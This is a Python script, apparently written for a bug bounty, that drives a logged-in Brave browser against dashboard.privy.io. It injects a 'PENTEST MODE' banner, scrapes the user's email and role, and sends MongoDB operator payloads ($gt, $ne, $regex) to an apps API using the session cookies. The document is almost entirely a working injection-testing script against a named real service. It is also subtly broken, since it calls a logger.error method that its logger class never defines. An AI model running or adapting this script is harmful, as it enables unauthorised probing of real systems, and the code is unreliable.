"""
🔥 PRIVY SQL/NoSQL INJECTION - CON FIRMA VISUAL
Marca el navegador controlado + Testing completo autenticado
"""
# -*- coding: utf-8 -*-
import sys
import io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

import time
import json
from datetime import datetime
import os
import subprocess

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("ERROR: DrissionPage no instalado")
    sys.exit(1)

class SQLiLogger:
    def __init__(self):
        self.log_file = 'privy_sqli_auth.log'
        self.vulns_file = 'privy_sqli_vulns_auth.json'
        self.screenshot_dir = 'privy_sqli_auth_screens'
        self.vulnerabilities = []
        self.tests_run = 0
        self.screenshot_count = 0
        
        os.makedirs(self.screenshot_dir, exist_ok=True)
        open(self.log_file, 'w').close()
    
    def log(self, level, msg):
        timestamp = datetime.now().strftime('%H:%M:%S')
        line = f"[{timestamp}] [{level:8s}] {msg}"
        
        colors = {'TEST': '\033[96m', 'VULN': '\033[91m', 'SUCCESS': '\033[92m',
                 'WARNING': '\033[93m', 'INFO': '\033[0m', 'ERROR': '\033[91m'}
        
        print(f"{colors.get(level, '\033[0m')}{line}\033[0m")
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    
    def screenshot(self, page, desc):
        self.screenshot_count += 1
        filename = f"{self.screenshot_count:03d}_{desc}.png"
        filepath = os.path.join(self.screenshot_dir, filename)
        try:
            page.get_screenshot(path=filepath)
            self.log('INFO', f"📸 {filename}")
            return filepath
        except: return None
    
    def test(self, name):
        self.tests_run += 1
        self.log('INFO', "\n"+"="*70)
        self.log('TEST', f"[#{self.tests_run}] {name}")
        self.log('INFO', "="*70)
    
    def vuln(self, vtype, sev, detail, url='', payload=''):
        vuln = {
            'id': len(self.vulnerabilities) + 1, 'type': vtype, 'severity': sev,
            'detail': detail, 'url': url, 'payload': payload,
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        
        emoji = {'CRITICAL': '🚨', 'HIGH': '⚠️', 'MEDIUM': '🔶', 'LOW': 'ℹ️'}
        self.log('VULN', f"{emoji.get(sev, '📌')} [{sev}] {vtype}")
        self.log('VULN', f"  → {detail}")
        self.log('VULN', f"  → Payload: {payload[:50]}...")
        
        with open(self.vulns_file, 'w') as f:
            json.dump(self.vulnerabilities, f, indent=2)
        return vuln
    
    def success(self, m): self.log('SUCCESS', f"✅ {m}")
    def info(self, m): self.log('INFO', m)
    def warn(self, m): self.log('WARNING', f"⚠️  {m}")

logger = SQLiLogger()

def connect_and_mark_brave():
    """Conectar a Brave y marcarlo con banner visual"""
    
    logger.info("="*70)
    logger.info("🔥 PRIVY SQL/NoSQL INJECTION - AUTENTICADO")
    logger.info("="*70)
    logger.info("Bounty: $3,000 - $10,000")
    logger.info("="*70)
    logger.info("")
    
    # Verificar Brave
    result = subprocess.run(['tasklist'], capture_output=True, text=True)
    if 'brave.exe' not in result.stdout:
        logger.error("Brave NO está abierto")
        return None
    
    logger.success("Brave detectado")
    
    brave_path = r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    
    try:
        co = ChromiumOptions()
        co.set_browser_path(brave_path)
        page = ChromiumPage(addr_or_opts=co)
        
        logger.success("Conectado a Brave!")
        logger.info("")
        
        # INYECTAR BANNER VISUAL
        logger.info("[*] Inyectando firma visual en navegador...")
        
        page.run_js('''
            // Crear banner de identificación
            (function() {
                // Remover banner anterior si existe
                const old = document.getElementById('pentest-banner');
                if (old) old.remove();
                
                // Crear nuevo banner
                const banner = document.createElement('div');
                banner.id = 'pentest-banner';
                banner.innerHTML = `
                    <div style="
                        position: fixed;
                        top: 0;
                        left: 0;
                        right: 0;
                        background: linear-gradient(90deg, #ff0000 0%, #ff4500 100%);
                        color: white;
                        padding: 10px;
                        text-align: center;
                        font-family: Arial, sans-serif;
                        font-size: 16px;
                        font-weight: bold;
                        z-index: 999999;
                        box-shadow: 0 2px 10px rgba(0,0,0,0.5);
                        border-bottom: 3px solid #fff;
                    ">
                        🔥 PENTEST MODE - CONTROLLED BY SCRIPT 🔥
                        <span style="margin-left: 20px; font-size: 14px;">
                            SQL/NoSQL Injection Testing
                        </span>
                    </div>
                `;
                
                document.body.insertBefore(banner, document.body.firstChild);
                
                // Ajustar body para que no se tape el contenido
                document.body.style.marginTop = '50px';
            })();
        ''')
        
        logger.success("✅ FIRMA VISUAL INYECTADA!")
        logger.info("  → Banner rojo en la parte superior")
        logger.info("  → Texto: '🔥 PENTEST MODE - CONTROLLED BY SCRIPT 🔥'")
        logger.info("")
        
        time.sleep(1)
        
        return page
    
    except Exception as e:
        logger.error(f"Error: {e}")
        return None

def verify_auth(page):
    """Verificar que estamos autenticados"""
    
    logger.test("Verificación de Autenticación")
    
    try:
        logger.info("Navegando a dashboard...")
        page.get('https://dashboard.privy.io', timeout=15)
        time.sleep(2)
        
        logger.screenshot(page, "dashboard_with_banner")
        
        # Verificar autenticación
        html = page.html.lower()
        
        if 'login' in html[:1000] or 'sign in' in html[:1000]:
            logger.error("NO estás logueado!")
            logger.info("Por favor haz login manualmente y presiona Enter...")
            input()
            
            # Reintentar
            page.get('https://dashboard.privy.io', timeout=15)
            time.sleep(2)
            html = page.html.lower()
        
        # Extraer info del usuario
        user_info = page.run_js('''
            (() => {
                // Buscar email en la página
                const emailMatch = document.body.textContent.match(/([a-zA-Z0-9._-]+@[a-zA-Z0-9._-]+\\.[a-zA-Z0-9_-]+)/gi);
                
                // Buscar role
                const roleMatch = document.body.textContent.match(/Role[:\\s]+(Admin|User|Owner)/i);
                
                return {
                    email: emailMatch ? emailMatch[0] : null,
                    role: roleMatch ? roleMatch[1] : null,
                    url: window.location.href
                };
            })()
        ''')
        
        if user_info:
            logger.success("AUTENTICACIÓN CONFIRMADA!")
            if user_info.get('email'):
                logger.info(f"  → Email: {user_info['email']}")
            if user_info.get('role'):
                logger.success(f"  → Role: {user_info['role']}")
            logger.info(f"  → URL: {user_info['url'][:60]}...")
        
        logger.info("")
        return True
        
    except Exception as e:
        logger.error(f"Error: {e}")
        return False

def test_authenticated_nosql(page):
    """Testing NoSQL con sesión autenticada"""
    
    logger.test("NoSQL Injection - Dashboard Autenticado")
    
    try:
        # Navegar a sección de apps
        logger.info("Navegando a Applications...")
        page.get('https://dashboard.privy.io/apps', timeout=15)
        time.sleep(2)
        
        logger.screenshot(page, "apps_section")
        
        # Test: Inyección en búsqueda/filtros
        logger.info("\n[*] Testing MongoDB operators en filtros...")
        
        nosql_tests = [
            ('{"$gt": ""}', 'Greater than bypass'),
            ('{"$ne": null}', 'Not equal bypass'),
            ('{"$regex": "^"}', 'Regex enumeration'),
        ]
        
        for payload, desc in nosql_tests:
            logger.info(f"\n  → {desc}")
            logger.info(f"    Payload: {payload}")
            
            # Intentar inyección en API
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/apps?filter=' + encodeURIComponent('{payload}'), {{
                            credentials: 'include'
                        }});
                        
                        if (resp.status === 200) {{
                            const data = await resp.json();
                            return {{
                                status: resp.status,
                                hasData: Array.isArray(data) && data.length > 0,
                                count: Array.isArray(data) ? data.length : 0
                            }};
                        }}
                        
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: e.toString()}};
                    }}
                }})()
            ''')
            
            if result and result.get('hasData'):
                logger.vuln('NOSQL_INJECTION', 'HIGH',
                          f"{desc} - Unauthorized data access via NoSQL operator",
                          '/api/v1/apps', payload)
                logger.screenshot(page, f"vuln_nosql_{logger.vulnerabilities[-1]['id']}")
            
            time.sleep(0.5)
        
        logger.info("\nNoSQL testing completado")
        
    except Exception as e:
        logger.error(f"Error: {e}")

def report():
    logger.info("\n"+"="*70)
    logger.info("📊 REPORTE FINAL")
    logger.info("="*70)
    logger.info("")
    
    logger.info(f"🧪 Tests: {logger.tests_run}")
    logger.info(f"📸 Screenshots: {logger.screenshot_count}")
    logger.info(f"🎯 Vulnerabilidades: {len(logger.vulnerabilities)}")
    logger.info("")
    
    if logger.vulnerabilities:
        logger.info("🚨 VULNERABILIDADES:")
        for v in logger.vulnerabilities:
            logger.info(f"  #{v['id']}: {v['type']} ({v['severity']})")
        
        value = sum({'CRITICAL': 10000, 'HIGH': 4000, 'MEDIUM': 1500}.get(v['severity'], 0) 
                   for v in logger.vulnerabilities)
        logger.success(f"\n💰 VALOR: ${value:,}")
    else:
        logger.info("No se encontraron vulnerabilidades")
    
    logger.info("")
    logger.success(f"💾 Logs: {logger.log_file}")
    logger.success(f"   Screenshots: {logger.screenshot_dir}/")

def main():
    try:
        page = connect_and_mark_brave()
        if not page:
            return
        
        if not verify_auth(page):
            logger.error("No se pudo verificar autenticación")
            return
        
        # Testing
        test_authenticated_nosql(page)
        
        report()
        
        logger.info("\n✅ Testing completado!")
        logger.info("El banner rojo permanece en el navegador")
        logger.info("")
        
    except KeyboardInterrupt:
        logger.info("\n\n⚠️  Interrumpido")
        report()
    except Exception as e:
        logger.error(f"Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
